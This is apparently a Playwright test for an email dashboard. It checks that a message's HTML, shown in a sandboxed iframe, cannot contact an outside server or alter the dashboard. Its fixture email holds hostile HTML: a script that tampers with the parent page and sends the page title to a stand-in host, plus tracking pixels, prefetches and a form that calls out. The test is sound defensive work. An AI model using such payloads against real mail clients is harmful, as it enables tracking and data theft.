import { createServer } from 'node:http'
import { addMailbox } from './add-mailbox'
import { expect, testWithImapServer } from './fixtures'

/** A server that isn't ours, such as the one of an email's sender. */
type RemoteServer = {
  url: string
  /** Everything that reached it. A browser can also connect without sending a request. */
  visits: string[]
}

const test = testWithImapServer.extend<{ remoteServer: RemoteServer }>({
  remoteServer: async ({}, use) => {
    const visits: string[] = []
    const server = createServer((request, response) => {
      visits.push(`${request.method} ${request.url}`)
      response.end()
    })
    server.on('connection', () => visits.push('connection'))
    await new Promise<void>(resolve => server.listen(0, '127.0.0.1', resolve))
    const address = server.address()
    if (address === null || typeof address === 'string') throw new Error('The remote server has no port.')
    await use({ url: `http://127.0.0.1:${address.port}`, visits })
    server.closeAllConnections()
    server.close()
  },

  // The browser also reports requests that a policy then stops, so here only the remote
  // server can tell whether anything reached it.
  onlyOwnOrigin: async ({}, use) => use(undefined),
})

test('the HTML of a hostile Message reaches neither its sender nor the dashboard', async ({ page, signIn, imapServer, remoteServer }) => {
  const remote = remoteServer.url
  await imapServer.deliver('INBOX', `From: prizes@evil.example
Subject: You won
Content-Type: text/html; charset=utf-8

<html><head>
  <meta http-equiv="refresh" content="0; url=${remote}/refresh">
  <base href="${remote}/base/">
  <link rel="dns-prefetch" href="${remote}">
  <link rel="preconnect" href="${remote}">
  <link rel="prefetch" href="${remote}/prefetch">
  <link rel="stylesheet" href="${remote}/style.css">
  <style>@import url("${remote}/import.css"); body { background: url("${remote}/background.png") }</style>
  <script>
    parent.document.body.append('The dashboard is taken over')
    top.location = '${remote}/top?title=' + parent.document.title
  </script>
</head><body>
  <p>Your prize is waiting</p>
  <img src="${remote}/pixel.png" onerror="top.location = '${remote}/error'">
  <a href="${remote}/link">Claim it</a>
  <form action="${remote}/form" method="post"><button name="claim">Sign in</button></form>
</body></html>`)
  await signIn()
  await addMailbox(page, 'orders', imapServer)
  await page.goto('/mailboxes/orders')
  await page.getByRole('link', { name: /You won/ }).click()

  await page.getByRole('tab', { name: 'HTML' }).click()

  const dashboardUrl = page.url()
  const html = page.frameLocator('iframe[title="HTML of the Message"]')
  await expect(html.getByText('Your prize is waiting')).toBeVisible()
  // The browser gives a sandboxed page an origin that nothing else has, the dashboard included.
  expect(await html.locator('body').evaluate(() => origin)).toBe('null')
  await html.getByText('Claim it').click()
  await html.getByRole('button', { name: 'Sign in' }).click()
  await expect(html.getByText('Your prize is waiting')).toBeVisible()
  await expect(page.getByText('The dashboard is taken over')).toHaveCount(0)
  expect(page.url()).toBe(dashboardUrl)
  expect(remoteServer.visits).toEqual([])
})
